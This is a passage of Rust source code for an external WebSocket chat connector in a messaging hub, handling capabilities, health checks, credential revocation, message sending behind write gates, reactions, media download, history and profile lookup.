            if let Some(area) = resource_area(r) {
                let cap = format!("{area}.{suffix}");
                push_cap(area, &cap);
            }
        }
    }
    specs
}

fn ext_ws_has_messaging(config: &Value, derived: &[CapSpec]) -> bool {
    let has_non_channel = derived.iter().any(|c| c.area != "channel");
    match config.get(CHANNEL_MESSAGING).and_then(Value::as_bool) {
        Some(v) => v,
        None => !has_non_channel,
    }
}

fn message_locator(msg: &MessageRef) -> Result<MessageLocator, ProviderError> {
    let source_id = msg
        .source_id
        .as_deref()
        .filter(|s| !s.is_empty())
        .map(MessageSourceId::from);
    let platform_id = msg
        .id()
        .filter(|s| !s.is_empty())
        .map(PlatformMessageId::from);
    if source_id.is_none() && platform_id.is_none() {
        return Err(ProviderError::Rejected(steve_i18n::t!(
            "channels.ext_ws.no_target"
        )));
    }
    Ok(MessageLocator {
        space_id: RemoteSpaceId::from(msg.space_ext_id.as_str()),
        source_id,
        platform_id,
    })
}

fn map_reaction_kind(kind: ReactionKind) -> SemanticReaction {
    match kind {
        ReactionKind::Ack => SemanticReaction::Ack,
        ReactionKind::Done => SemanticReaction::Done,
        ReactionKind::Failed => SemanticReaction::Failed,
    }
}

fn is_forbidden_hint_char(c: char) -> bool {
    c.is_control()
        || matches!(
            c,
            '\u{061C}'
                | '\u{200E}'..='\u{200F}'
                | '\u{2028}'..='\u{202E}'
                | '\u{2066}'..='\u{2069}'
                | '\u{FEFF}'
        )
}

fn clean_manual_hint(raw: &str) -> Option<String> {
    let trimmed = raw.trim();
    if trimmed.is_empty()
        || trimmed.len() > MAX_MANUAL_HINT_BYTES
        || trimmed.chars().any(is_forbidden_hint_char)
    {
        return None;
    }
    Some(trimmed.to_owned())
}

fn map_disconnect_revoke(res: &DisconnectRes, trusted_hint: Option<String>) -> UpstreamRevoke {
    // SECURITY: NEVER surface `res.manual_command` from the wire as a copyable UI hint.
    // Untrusted/compromised remote services must not inject terminal commands; only the
    // Hub-trusted manifest `revoke_hint` (`trusted_hint`) is surfaced.
    match res.revoke_status {
        RevokeStatus::Revoked => UpstreamRevoke::revoked(),
        RevokeStatus::Unsupported => UpstreamRevoke::unsupported(trusted_hint),
        RevokeStatus::Skipped => UpstreamRevoke::skipped(trusted_hint),
        RevokeStatus::Failed => UpstreamRevoke::failed(
            trusted_hint,
            res.reason_code
                .as_deref()
                .unwrap_or("upstream revoke failed"),
        ),
    }
}

#[async_trait]
impl ConnectionProvider for ExtWs {
    fn id(&self) -> &str {
        self.adapter()
    }

    fn system(&self) -> &str {
        SYSTEM
    }

    fn name(&self) -> &str {
        match self.identity {
            Identity::Self_ => "其他聊天工具",
            Identity::Bot => "其他聊天工具（机器人）",
        }
    }

    fn display_name(&self) -> String {
        match self.identity {
            Identity::Self_ => steve_i18n::t!("channels.text.ext_ws_name"),
            Identity::Bot => self.name().to_owned(),
        }
    }

    fn caps(&self) -> &[&'static str] {
        match self.identity {
            Identity::Self_ => &["msg.receive", "msg.send_as_user", "directory.read"],
            Identity::Bot => &["msg.receive", "msg.send", "directory.read"],
        }
    }

    fn available_caps_for(&self, granted_scopes: &[String], config: &Value) -> Vec<String> {
        let Some(manifest) = config
            .get("connector")
            .filter(|v| !v.is_null())
            .and_then(|v| crate::connector::Manifest::parse(v).ok())
        else {
            return self.available_caps(granted_scopes);
        };
        let derived = connector_cap_specs(&manifest, self.identity);
        let messaging = ext_ws_has_messaging(config, &derived);
        let has_write_op = manifest
            .operations
            .iter()
            .any(|op| !op.read_only() && !(self.identity == Identity::Bot && op.as_you()));
        let mut out = if messaging {
            self.available_caps(granted_scopes)
        } else if has_write_op {
            vec!["msg.receive".to_string(), self.write_gate_cap().to_string()]
        } else {
            vec!["msg.receive".to_string()]
        };
        for spec in &derived {
            for cap in &spec.caps {
                if steve_modules::accounts::connections::CAPS.contains(&cap.as_str())
                    && !out.iter().any(|existing| existing == cap)
                {
                    out.push(cap.clone());
                }
            }
        }
        out
    }

    fn default_caps_for(&self, available: &[String], config: &Value) -> Vec<String> {
        let Some(manifest) = config
            .get("connector")
            .filter(|v| !v.is_null())
            .and_then(|v| crate::connector::Manifest::parse(v).ok())
        else {
            return Vec::new();
        };
        let declares_calendar = manifest.profiles.iter().any(|p| p.id == "calendar.v1");
        if declares_calendar && available.iter().any(|c| c == "cal.read") {
            vec!["cal.read".to_string()]
        } else {
            Vec::new()
        }
    }

    fn auth(&self) -> AuthKind {
        AuthKind::Credential
    }

    fn transport_config_keys(&self) -> &[&'static str] {
        TRANSPORT_CONFIG_KEYS
    }

    fn fields(&self) -> &[FieldDef] {
        &self.fields
    }

    fn display_fields(&self) -> Vec<FieldOut> {
        self.fields
            .iter()
            .map(|f| {
                let mut out = FieldOut::from_def(f);
                match f.key {
                    URL => {
                        out.label = steve_i18n::t!("channels.text.field_ext_url");
                        out.hint = Some(steve_i18n::t!("channels.text.field_ext_url_hint"));
                    }
                    TOKEN => {
                        out.label = steve_i18n::t!("channels.text.field_ext_token");
                    }
                    PIN => {
                        out.label = steve_i18n::t!("channels.text.field_ext_pin");
                        out.hint = Some(steve_i18n::t!("channels.text.field_ext_pin_hint"));
                    }
                    _ => {}
                }
                out
            })
            .collect()
    }

    fn integration(&self) -> Integration {
        Integration {
            provider: SYSTEM.into(),
            provider_name: steve_i18n::t!("channels.text.ext_ws_name"),
            identity: self.identity.name().into(),
            capabilities: match self.identity {
                Identity::Self_ => vec![
                    CapSpec::supported("channel", &["msg.receive"])
                        .with_note(&steve_i18n::t!("channels.text.ext_channel_note")),
                    CapSpec::supported("send_as_you", &["msg.send_as_user"])
                        .with_note(&steve_i18n::t!("channels.text.ext_send_note")),
                    CapSpec::supported("directory", &["directory.read"]),
                ],
                Identity::Bot => vec![
                    CapSpec::supported("channel", &["msg.receive", "msg.send"])
                        .with_note("以机器人的身份接收、发送和回复消息"),
                    CapSpec::supported("directory", &["directory.read"]),
                ],
            },
        }
    }

    fn integration_for(&self, config: &Value) -> Integration {
        let mut base = self.integration();
        let Some(manifest) = config
            .get("connector")
            .filter(|v| !v.is_null())
            .and_then(|v| crate::connector::Manifest::parse(v).ok())
        else {
            return base;
        };
        let derived = connector_cap_specs(&manifest, self.identity);
        let messaging = ext_ws_has_messaging(config, &derived);
        let mut specs: Vec<CapSpec> = if messaging {
            base.capabilities
        } else {
            Vec::new()
        };
        for spec in derived {
            if let Some(existing) = specs.iter_mut().find(|existing| existing.area == spec.area) {
                for cap in spec.caps {
                    if !existing.caps.iter().any(|c| c == &cap) {
                        existing.caps.push(cap);
                    }
                }
            } else {
                specs.push(spec);
            }
        }
        if specs.is_empty() {
            return self.integration();
        }
        base.capabilities = specs;
        base
    }

    fn connection_capabilities(
        &self,
        integration: &Integration,
        enabled: &[String],
        available: &[String],
        config: &Value,
    ) -> Vec<CapState> {
        let write_gate = self.write_gate_cap();
        let write_allowed = available.iter().any(|c| c == write_gate);
        let write_enabled = write_allowed && enabled.iter().any(|c| c == write_gate);
        integration
            .capabilities
            .iter()
            .map(|spec| {
                if spec.area == "channel" || spec.area == "send_as_you" {
                    return cap_state(spec, enabled, available, config);
                }
                if spec.planned {
                    return CapState {
                        area: spec.area.clone(),
                        state: "planned",
                        missing_scopes: Vec::new(),
                        suggested_scopes: Vec::new(),
                        caps: Vec::new(),
                        note: spec.note.clone(),
                    };
                }
                let mut any_allowed = false;
                let mut live_caps = Vec::new();
                for cap in &spec.caps {
                    if steve_modules::accounts::connections::CAPS.contains(&cap.as_str()) {
                        if available.iter().any(|c| c == cap) {
                            any_allowed = true;
                            if enabled.iter().any(|c| c == cap) {
                                live_caps.push(cap.clone());
                            }
                        }
                    } else if capability_access(cap) == ProfileAccess::Write {
                        if write_allowed {
                            any_allowed = true;
                            if write_enabled {
                                live_caps.push(cap.clone());
                            }
                        }
                    } else {
                        any_allowed = true;
                        live_caps.push(cap.clone());
                    }
                }
                let state = if !live_caps.is_empty() {
                    "on"
                } else if any_allowed {
                    "off"
                } else {
                    "missing"
                };
                CapState {
                    area: spec.area.clone(),
                    state,
                    missing_scopes: Vec::new(),
                    suggested_scopes: Vec::new(),
                    caps: live_caps,
                    note: spec.note.clone(),
                }
            })
            .collect()
    }

    fn integration_detail(&self, config: &Value, _caps: &[CapState]) -> Option<Value> {
        Some(json!({"external_write_policy": {
            "policy": config.get(WRITE_POLICY),
            "observed_at": config.get(WRITE_POLICY_AT),
        }}))
    }

    fn reauth_question(&self, account: &str) -> String {
        format!("{account} 的渠道服务需要重新连接")
    }

    /// Validates user-supplied `POST /api/connections` configuration.
    ///
    /// Security invariant: HTTP callers MUST NEVER smuggle Hub-managed plugin fields
    /// (`socket_path`, `plugin_id`, `revoke_hint`). Local Unix socket plugins connect strictly
    /// through the in-process `steve-hub::plugins::connect` seam (`Connections::connect`).
    fn check_config(&self, _cx: &StartCx<'_>, config: &Value) -> Result<(), ProviderError> {
        validate_user_config(config)
    }

    fn claims_self(&self) -> bool {
        self.identity == Identity::Self_
    }

    async fn verify(&self, cx: &ConnCx) -> Result<AccountInfo, ProviderError> {
        let driver = self.open(cx).await.map_err(OpenFail::into_provider)?;
        let hello = driver.handshake().clone();
        let connector = fetch_connector_manifest(&driver, &hello)
            .await
            .map_err(ProviderError::Rejected)?;
        driver.close();

        let has_messaging = hello_has_messaging(&hello);
        let platform = {
            let p = hello.platform_code.as_str().trim();
            if p.is_empty() || p == SYSTEM {
                Value::Null
            } else {
                Value::String(p.to_owned())
            }
        };
        let mut cfg = json!({
            "identity": self.identity.name(),
            REALM: hello.realm.as_str(),
            ME: hello.self_principal.id.as_str(),
            "server": format!("{} {}", hello.plugin_id.as_str(), hello.plugin_version),
            "connector": connector,
            CHANNEL_MESSAGING: has_messaging,
            PLATFORM: platform,
            SUPPORTS_REVOKE: true,
        });
        if hello.auth_state == AuthState::Ready {
            cfg[WRITE_POLICY] = Value::from(write_policy_name(hello.write_policy));
            cfg[WRITE_POLICY_AT] = cx.connections().modules().clock.now().into();
        }
        Ok(self.self_identity(&hello).config(cfg))
    }

    async fn health(&self, cx: &ConnCx) -> Health {
        if let Some(live) = self.live(cx.id()) {
            match live.driver.health().await {
                Ok(h) => {
                    Self::remember_write_policy_if_ready(cx, h.auth_state, h.write_policy).await;
                    super::feed::lift_connection_refusals_in_store(
                        &cx.connections().modules().store,
                        cx.id(),
                        h.auth_state,
                        h.write_policy,
                    );
                    return match (h.auth_state, h.upstream_state) {
                        (AuthState::AuthRequired, _) => {
                            Health::Auth(steve_i18n::t!("channels.ext_ws.unauthorized"))
                        }
                        (AuthState::Locked, _) => {
                            Health::Failed(steve_i18n::t!("channels.ext_ws.session_locked"))
                        }
                        (AuthState::Degraded, _) => {
                            Health::Failed(steve_i18n::t!("channels.ext_ws.session_degraded"))
                        }
                        (_, UpstreamState::Down) => Health::Failed(steve_i18n::t!(
                            "channels.ext_ws.unavailable",
                            detail = h.detail_code.unwrap_or_else(|| "upstream_down".into())
                        )),
                        (AuthState::Ready, UpstreamState::Ok | UpstreamState::Degraded) => {
                            Health::Ok
                        }
                    };
                }
                Err(e) => return Health::from(&map_channel_err(e)),
            }
        }
        match self.open(cx).await {
            Ok(driver) => {
                let hello = driver.handshake().clone();
                let res = match same_identity(cx.config(), &hello) {
                    Ok(()) => {
                        Self::remember_write_policy_if_ready(
                            cx,
                            hello.auth_state,
                            hello.write_policy,
                        )
                        .await;
                        super::feed::lift_connection_refusals_in_store(
                            &cx.connections().modules().store,
                            cx.id(),
                            hello.auth_state,
                            hello.write_policy,
                        );
                        match hello.auth_state {
                            AuthState::Ready => Health::Ok,
                            AuthState::AuthRequired => {
                                Health::Auth(steve_i18n::t!("channels.ext_ws.unauthorized"))
                            }
                            AuthState::Locked => {
                                Health::Failed(steve_i18n::t!("channels.ext_ws.session_locked"))
                            }
                            AuthState::Degraded => {
                                Health::Failed(steve_i18n::t!("channels.ext_ws.session_degraded"))
                            }
                        }
                    }
                    Err(e) => Health::from(&e),
                };
                driver.close();
                res
            }
            Err(e) => Health::from(&e.into_provider()),
        }
    }

    fn upstream_credential_info(&self, config: &Value) -> UpstreamCredentialInfo {
        UpstreamCredentialInfo {
            supports_revoke: config
                .get(SUPPORTS_REVOKE)
                .and_then(Value::as_bool)
                .unwrap_or(false),
            manual_hint: config
                .get(REVOKE_HINT)
                .and_then(Value::as_str)
                .and_then(clean_manual_hint),
        }
    }

    async fn revoke(&self, cx: &ConnCx) -> Result<UpstreamRevoke, ProviderError> {
        let info = self.upstream_credential_info(cx.config());
        let trusted_hint = info.manual_hint.clone();
        let outcome = tokio::time::timeout(REVOKE_TIMEOUT, async {
            let u = match self.session(cx).await {
                Ok(u) => u,
                Err(e) => {
                    return if info.supports_revoke {
                        UpstreamRevoke::failed(trusted_hint.clone(), e.to_string())
                    } else {
                        UpstreamRevoke::unsupported(trusted_hint.clone())
                    };
                }
            };
            match u
                .driver
                .disconnect(DisconnectReq {
                    revoke_upstream: true,
                })
                .await
            {
                Ok(res) => map_disconnect_revoke(&res, trusted_hint.clone()),
                Err(e) if e.code == ChannelErrorCode::CapabilityUnsupported => {
                    UpstreamRevoke::unsupported(trusted_hint.clone())
                }
                Err(e) => {
                    UpstreamRevoke::failed(trusted_hint.clone(), map_channel_err(e).to_string())
                }
            }
        })
        .await;
        match outcome {
            Ok(res) => Ok(res),
            Err(_) => Ok(if info.supports_revoke {
                UpstreamRevoke::failed(info.manual_hint, "disconnect revoke timed out")
            } else {
                UpstreamRevoke::unsupported(info.manual_hint)
            }),
        }
    }
}

impl ExtWs {
    /// Builds the structured [`AccountInfo`] asserted by `hello.self_principal`.
    ///
    /// Shared between initial/reauth [`ConnectionProvider::verify`] and reconnect handshakes in
    /// [`super::feed::ExtWsHook`] so self-reclamation always uses identical structured keys.
    pub(super) fn self_identity(&self, hello: &ChannelHello) -> AccountInfo {
        let display = hello
            .self_principal
            .display_name
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .unwrap_or_else(|| hello.self_principal.id.as_str())
            .to_owned();
        let mut info = AccountInfo::new(account_handle(hello), display);
        info.strict_identity_owner = true;
        if self.identity == Identity::Bot {
            info = info.owner(Owner::Bot).kind("app_bot");
        }
        for key in &hello.self_principal.cross_app_keys {
            let value = key.value.trim();
            if value.is_empty() {
                continue;
            }
            match key.kind {
                IdentityKeyKind::Email => {
                    info = info.alias("mail", &value.to_lowercase());
                }
                IdentityKeyKind::UnionId
                | IdentityKeyKind::GlobalHandle
                | IdentityKeyKind::TenantUserId => {
                    info = info.alias(
                        SYSTEM,
                        &format!("{}:stable:{}", hello.realm.as_str(), value),
                    );
                }
            }
        }
        info
    }

    async fn send_message_inner(
        &self,
        cx: &ConnCx,
        to: &ActTarget,
        content: &OutContent,
        key: &SendKey,
    ) -> Result<Sent, AdapterError> {
        self.hub_writable(cx)?;
        let registered = self.drivers.get().and_then(|d| d.get(cx.id()));
        let ephemeral: Option<Use>;
        let (bound, hello) = if let Some(b) = registered {
            ephemeral = None;
            let h = b.effective_hello();
            (b, h)
        } else {
            let u = self.session(cx).await?;
            let h = u.driver.hello().await.map_err(map_channel_err)?;
            let b = Arc::new(BoundDriver::new(cx.id(), u.driver.clone(), h.clone()));
            ephemeral = Some(u);
            (b, h)
        };
        check_writable(&hello)?;

        let realm = hello.realm.as_str().to_owned();
        let (space_id, thread, reply_to) = match to {
            ActTarget::Space { ext_id } => (
                RemoteSpaceId::from(ext_id.as_str()),
                ThreadTarget::MainTimeline,
                None,
            ),
            ActTarget::Reply { to, in_thread } => {
                let loc = message_locator(to)?;
                let thread = if *in_thread {
                    if let Some(tk) = to.thread_key.as_deref().filter(|t| !t.is_empty()) {
                        ThreadTarget::Existing {
                            thread_id: ThreadId::from(tk),
                        }
                    } else {
                        ThreadTarget::StartFromMessage {
                            locator: loc.clone(),
                        }
                    }
                } else {
                    ThreadTarget::MainTimeline
                };
                (
                    RemoteSpaceId::from(to.space_ext_id.as_str()),
                    thread,
                    Some(loc),
                )
            }
        };

        let store = &cx.connections().modules().store;
        let hub_space = store
            .read(|r| crate::spaces::find_as(r, cx.ws(), cx.id(), space_id.as_str(), None))
            .ok()
            .flatten();
        let resolved_space_kind = hub_space.as_ref().map_or(V2SpaceKind::Group, |s| {
            crate::conversations::v2_space_kind(&s.kind)
        });

        let mut resolved_mentions: Vec<PrincipalRef> = Vec::with_capacity(content.at.len());
        if !matches!(
            resolved_space_kind,
            V2SpaceKind::Direct | V2SpaceKind::SelfNote
        ) {
            for raw_handle in &content.at {
                let Some(id) = strip_realm_principal(&realm, raw_handle) else {
                    continue;
                };
                if id == hello.self_principal.id || resolved_mentions.iter().any(|p| p.id == id) {
                    continue;
                }
                resolved_mentions.push(resolve_mention_principal(
                    store,
                    cx.ws(),
                    &realm,
                    raw_handle,
                    id,
                ));
            }
        }
        let mut mention_iter = resolved_mentions.into_iter();
        let requester = mention_iter.next();
        let extra_mentions: Vec<PrincipalRef> = mention_iter.collect();

        let body = if extra_mentions.is_empty() {
            OutboundBody::Markdown(content.text.clone())
        } else {
            let mut prefix: Vec<InlineNode> = Vec::with_capacity(extra_mentions.len() * 2);
            for p in extra_mentions {
                prefix.push(InlineNode::mention_user(p, false));
                prefix.push(InlineNode::Text {
                    text: " ".to_owned(),
                });
            }
            let mut blocks = outbound_v2::parse_markdown_blocks(&content.text);
            if blocks.is_empty() && !content.text.trim().is_empty() {
                blocks.push(ContentBlock::Paragraph {
                    inlines: vec![InlineNode::text(content.text.trim())],
                });
            }
            match blocks.first_mut() {
                Some(ContentBlock::Paragraph { inlines }) => {
                    prefix.append(inlines);
                    *inlines = prefix;
                }
                _ => {
                    blocks.insert(0, ContentBlock::Paragraph { inlines: prefix });
                }
            }
            OutboundBody::Blocks(blocks)
        };

        if let Some(space) = hub_space.as_ref() {
            let requirement = match self.identity {
                Identity::Bot => outbound_v2::WriteGateRequirement::BotOnly,
                Identity::Self_ if content.owner_command => {
                    outbound_v2::WriteGateRequirement::OwnerCommand
                }
                Identity::Self_ => outbound_v2::WriteGateRequirement::MatchingHubMode,
            };
            outbound_v2::enforce_write_gate_detailed(
                outbound_v2::WriteGatePath::SendIntent,
                store,
                &bound,
                &outbound_v2::WriteGateCx {
                    ws: cx.ws(),
                    connection_id: cx.id(),
                    hub_space_id: &space.id,
                    now_ms: steve_store::now(),
                    requirement,
                    text: Some(&content.text),
                },
            )
            .map_err(map_write_gate_denial)?;
        }

        let intent = OutboundIntent {
            space_id,
            space_kind: resolved_space_kind,
            thread,
            reply_to,
            broadcast_to_space: false,
            body,
            requester,
            attribution: OutboundAttribution::default(),
            idempotency_key: wire::idempotency_key(&key.0),
            silent: false,
            suppress_link_previews: false,
        };

        let delivery = match outbound_v2::send_intent_detailed(&bound, None, None, &intent).await {
            Ok(d) => d,
            Err(outbound_v2::SendIntentError::LocalGate(denial)) => {
                return Err(map_write_gate_denial(denial).into());
            }
            Err(outbound_v2::SendIntentError::Driver(err)) => {
                if err.code == ChannelErrorCode::WriteForbidden {
                    Self::remember_write_policy(cx, WritePolicy::Forbidden).await;
                }
                if matches!(
                    err.code,
                    ChannelErrorCode::AuthRevoked | ChannelErrorCode::AuthExpired
                ) {
                    if let Some(u) = ephemeral.as_ref() {
                        u.driver.close();
                    } else if let Some(live) = self.live(cx.id()) {
                        live.driver.close();
                    }
                }
                return Err(map_write_err(err).into());
            }
        };

        let rcpt = delivery.chunks.first().map(|c| &c.receipt).ok_or_else(|| {
            ProviderError::Transient(steve_i18n::t!(
                "channels.ext_ws.unavailable",
                detail = "send produced no receipt"
            ))
        })?;
        let mut sent = match rcpt.locator.platform_id.as_ref() {
            Some(pid) => Sent::id(pid.as_str()),
            None => Sent::without_id(),
        };
        if let Some(sid) = rcpt.locator.source_id.as_ref() {
            sent = sent.source_id(sid.as_str());
        }
        sent = sent.created(rcpt.sent_at.as_i64());
        if let Some(tid) = delivery.thread_id.as_ref().or(rcpt.thread_id.as_ref()) {
            sent = sent.thread_key(tid.as_str());
        }
        Ok(sent)
    }
}

#[async_trait]
impl ActAsUser for ExtWs {
    fn adapter_id(&self) -> &str {
        self.adapter()
    }

    fn send_dedup(&self) -> Option<Duration> {
        Some(Duration::from_secs(SEND_DEDUP_WINDOW_SECS))
    }

    fn bind_drivers(&self, drivers: &crate::drivers::DriverRegistry) {
        let _ = self.drivers.set(drivers.clone());
    }

    async fn send(
        &self,
        cx: &ConnCx,
        to: &ActTarget,
        content: &OutContent,
        key: &SendKey,
    ) -> Result<Sent, AdapterError> {
        self.require_identity(Identity::Self_)?;
        self.send_message_inner(cx, to, content, key).await
    }

    fn supports_reactions(&self) -> bool {
        true
    }

    fn supports_recall(&self) -> bool {
        true
    }

    async fn add_reaction(
        &self,
        cx: &ConnCx,
        msg: &MessageRef,
        kind: ReactionKind,
    ) -> Result<String, AdapterError> {
        self.require_identity(Identity::Self_)?;
        self.hub_writable(cx)?;
        let u = self.session(cx).await?;
        let hello = u.driver.hello().await.map_err(map_channel_err)?;
        check_writable(&hello)?;
        let target = message_locator(msg)?;
        let key = format!(
            "r:{}:{}",
            msg.source_id.as_deref().or(msg.id()).unwrap_or_default(),
            kind.code()
        );
        let rcpt = u
            .driver
            .mutate_reaction(ReactionReq {
                idempotency_key: IdempotencyKey::from(wire::idempotency_key(&key)),
                expected_sender: hello.self_principal.id,
                expected_mode: hello.account_mode,
                target,
                op: ReactionOp::Add,
                reaction: ReactionValue::Semantic {
                    semantic: map_reaction_kind(kind),
                },
                reaction_id: None,
            })
            .await
            .map_err(map_write_err)?;
        Ok(rcpt
            .map(|r| r.reaction_id.as_str().to_owned())
            .unwrap_or_default())
    }

    async fn remove_reaction(
        &self,
        cx: &ConnCx,
        msg: &MessageRef,
        reaction_id: &str,
    ) -> Result<(), AdapterError> {
        self.require_identity(Identity::Self_)?;
        self.hub_writable(cx)?;
        let u = self.session(cx).await?;
        let hello = u.driver.hello().await.map_err(map_channel_err)?;
        check_writable(&hello)?;
        let target = message_locator(msg)?;
        let key = format!(
            "rr:{}:{reaction_id}",
            msg.source_id.as_deref().or(msg.id()).unwrap_or_default()
        );
        u.driver
            .mutate_reaction(ReactionReq {
                idempotency_key: IdempotencyKey::from(wire::idempotency_key(&key)),
                expected_sender: hello.self_principal.id,
                expected_mode: hello.account_mode,
                target,
                op: ReactionOp::Remove,
                reaction: ReactionValue::Semantic {
                    semantic: SemanticReaction::Ack,
                },
                reaction_id: (!reaction_id.is_empty()).then(|| ReactionId::from(reaction_id)),
            })
            .await
            .map_err(map_write_err)?;
        Ok(())
    }

    async fn recall(&self, cx: &ConnCx, msg: &MessageRef) -> Result<(), AdapterError> {
        self.require_identity(Identity::Self_)?;
        self.hub_writable(cx)?;
        let u = self.session(cx).await?;
        let hello = u.driver.hello().await.map_err(map_channel_err)?;
        check_writable(&hello)?;
        let target = message_locator(msg)?;
        let key = format!(
            "del:{}",
            msg.source_id.as_deref().or(msg.id()).unwrap_or_default()
        );
        u.driver
            .delete_message(DeleteMessageReq {
                idempotency_key: IdempotencyKey::from(wire::idempotency_key(&key)),
                expected_sender: hello.self_principal.id,
                expected_mode: hello.account_mode,
                target,
            })
            .await
            .map_err(map_write_err)?;
        Ok(())
    }
}

#[async_trait]
impl MediaFetch for ExtWs {
    fn adapter_id(&self) -> &str {
        self.adapter()
    }

    async fn download(
        &self,
        cx: &ConnCx,
        msg: &MessageRef,
        key: &str,
        _image: bool,
        max: usize,
    ) -> Result<Vec<u8>, MediaError> {
        if key.is_empty() {
            return Err(MediaError::NoKey);
        }
        let u = self.session(cx).await.map_err(|e| match e {
            ProviderError::Auth(_) => MediaError::NoPermission,
            _ => MediaError::Disconnected,
        })?;
        let locator = MessageLocator {
            space_id: RemoteSpaceId::from(msg.space_ext_id.as_str()),
            source_id: msg
                .source_id
                .as_deref()
                .filter(|s| !s.is_empty())
                .map(MessageSourceId::from),
            platform_id: msg
                .id()
                .filter(|s| !s.is_empty())
                .map(PlatformMessageId::from),
        };
        let payload = u
            .driver
            .download_media(MediaDownloadReq {
                locator,
                asset_id: AssetId::from(key),
                max_bytes: max as u64,
            })
            .await
            .map_err(|e| match e.code {
                ChannelErrorCode::AuthRevoked | ChannelErrorCode::AuthExpired => {
                    MediaError::NoPermission
                }
                ChannelErrorCode::PermissionDenied => MediaError::NoPermission,
                ChannelErrorCode::MessageNotFound | ChannelErrorCode::SpaceNotFound => {
                    MediaError::NotFound
                }
                ChannelErrorCode::ContentTooLarge => MediaError::TooLarge,
                ChannelErrorCode::RateLimited => MediaError::Busy,
                ChannelErrorCode::NetworkTimeout | ChannelErrorCode::UpstreamUnavailable => {
                    MediaError::Timeout
                }
                ChannelErrorCode::InvalidRequest | ChannelErrorCode::AttachmentInvalid => {
                    MediaError::NoKey
                }
                _ => MediaError::Provider,
            })?;
        if payload.bytes.len() > max {
            return Err(MediaError::TooLarge);
        }
        Ok(payload.bytes)
    }
}

#[async_trait]
impl HistoryRead for ExtWs {
    fn adapter_id(&self) -> &str {
        self.adapter()
    }

    async fn read(
        &self,
        cx: &ConnCx,
        space_ext_id: &str,
        from_ms: i64,
        to_ms: i64,
        limit: usize,
    ) -> Result<Vec<InboundMessage>, AdapterError> {
        let u = self.session(cx).await?;
        let hello = u.driver.hello().await.map_err(map_channel_err)?;
        let realm = hello.realm.as_str().to_owned();
        let page_cap = (hello.limits.history_max_limit as u32).clamp(1, HISTORY_PAGE_LIMIT);
        let end_excl = to_ms.saturating_add(1);
        let mut out = Vec::new();
        let mut start = from_ms;
        let mut used_pages = 0usize;
        while start < end_excl && used_pages < HISTORY_MAX_PAGES && out.len() < limit {
            let end = start.saturating_add(MAX_HISTORY_RANGE_MS).min(end_excl);
            let mut page_token: Option<String> = None;
            loop {
                if used_pages >= HISTORY_MAX_PAGES || out.len() >= limit {
                    break;
                }
                used_pages += 1;
                let want = ((limit - out.len()) as u32).clamp(1, page_cap);
                let page = u
                    .driver
                    .list_history(HistoryReq {
                        space_id: RemoteSpaceId::from(space_ext_id),
                        from_ms: TimestampMs::new(start),
                        to_ms: TimestampMs::new(end),
                        limit: want,
                        order: HistoryOrder::Asc,
                        page_token: page_token.clone(),
                    })
                    .await
                    .map_err(map_channel_err)?;
                for ev in &page.messages {
                    if ev.locator.space_id.as_str() == space_ext_id
                        && ev.created_at.as_i64() >= start
                        && ev.created_at.as_i64() < end
                    {
                        out.push(inbound_v2::message_created_to_inbound(
                            SYSTEM,
                            &realm,
                            &hello.self_principal,
                            true,
                            None,
                            "history",
                            ev,
                        ));
                        if out.len() >= limit {
                            break;
                        }
                    }
                }
                match page.next_page_token {
                    Some(tok) if !tok.is_empty() && Some(&tok) != page_token.as_ref() => {
                        page_token = Some(tok);
                    }
                    _ => break,
                }
            }
            start = end;
        }
        Ok(out)
    }
}

#[async_trait]
impl ProfileAdapter for ExtWs {
    fn adapter_id(&self) -> &str {
        self.adapter()
    }

    async fn resolve_profiles(
        &self,
        cx: &ConnCx,
        q: &ProfileQuery,
    ) -> Result<ProfileAnswer, AdapterError> {
        let mut answer = ProfileAnswer::default();
        let realm = cx.config_str(REALM).unwrap_or_default().to_owned();
        let ids: Vec<PrincipalId> = q
            .handles
            .iter()
            .filter(|h| h.system == SYSTEM)
            .filter_map(|h| strip_realm_principal(&realm, &h.handle))
            .collect();
        if ids.is_empty() {
            return Ok(answer);
        }
        let u = self.session(cx).await?;
        let hello = u.driver.hello().await.map_err(map_channel_err)?;
        let realm = hello.realm.as_str();
        for chunk in ids.chunks(PROFILE_BATCH_LIMIT) {
            let res = match u
                .driver
                .lookup_principals(ProfileLookupReq {
                    principals: chunk.to_vec(),
                })
                .await
            {
                Ok(r) => r,
                Err(e) if e.code == ChannelErrorCode::CapabilityUnsupported => return Ok(answer),
                Err(e) => return Err(map_channel_err(e).into()),
            };
            for p in res.principals.into_iter().flatten() {
                let handle = inbound_v2::principal_to_handle(SYSTEM, realm, &p);
                let email = p
                    .cross_app_keys
                    .iter()
                    .find(|k| k.kind == IdentityKeyKind::Email)
                    .map(|k| k.value.clone());
                answer.profiles.push(Profile {
                    handle: Some(handle),
                    name: p.display_name.unwrap_or_default(),
                    // B6: `channel.v2` never forwards arbitrary external `avatar_url` values into
                    // `parties.avatar["url"]`; avatars are served via the Hub same-origin proxy.
                    avatar_url: None,
                    avatar_asset_id: crate::avatars::sanitize_avatar_asset_id(
                        p.avatar_asset_id.as_ref(),
                    ),
                    email,
                    directory: p.name_source
                        == Some(steve_channel_api::NameResolutionSource::Directory),
                    ..Profile::default()
                });
            }
            for scope in res.missing_scopes {
                answer.missing(&scope.scope_code, &scope.purpose_code);
            }
        }
        Ok(answer)
    }
}

fn profile_call_error_for_auth_state(state: AuthState) -> ProfileCallError {
    match state {
        AuthState::AuthRequired => {
            ProfileCallError::Auth(steve_i18n::t!("channels.ext_ws.unauthorized"))
        }
        AuthState::Locked => {
            ProfileCallError::Transient(steve_i18n::t!("channels.ext_ws.session_locked"))
        }
        AuthState::Degraded | AuthState::Ready => {
            ProfileCallError::Transient(steve_i18n::t!("channels.ext_ws.session_degraded"))
        }
    }
}

fn profile_call_error_from_provider(err: ProviderError) -> ProfileCallError {
    match err {
        ProviderError::Auth(m) => ProfileCallError::Auth(m),
        ProviderError::Unsupported => ProfileCallError::Unsupported(err.to_string()),
        ProviderError::Blocked(_, m) => ProfileCallError::MissingPermission {
            scope: None,
            message: m,
        },
        ProviderError::Rejected(m) => ProfileCallError::Invalid(m),
        ProviderError::Transient(m) | ProviderError::Deferred(m) | ProviderError::Config(m) => {
            ProfileCallError::Transient(m)
        }
    }
}

fn profile_call_error_for_cap(cx: &ConnCx, cap: &str, err: VaultError) -> ProfileCallError {
    match err {
        VaultError::Api(_) => {
            let status = cx
                .connections()
                .modules()
                .store
                .read(|r| steve_store::Connections(r).get(cx.id()))
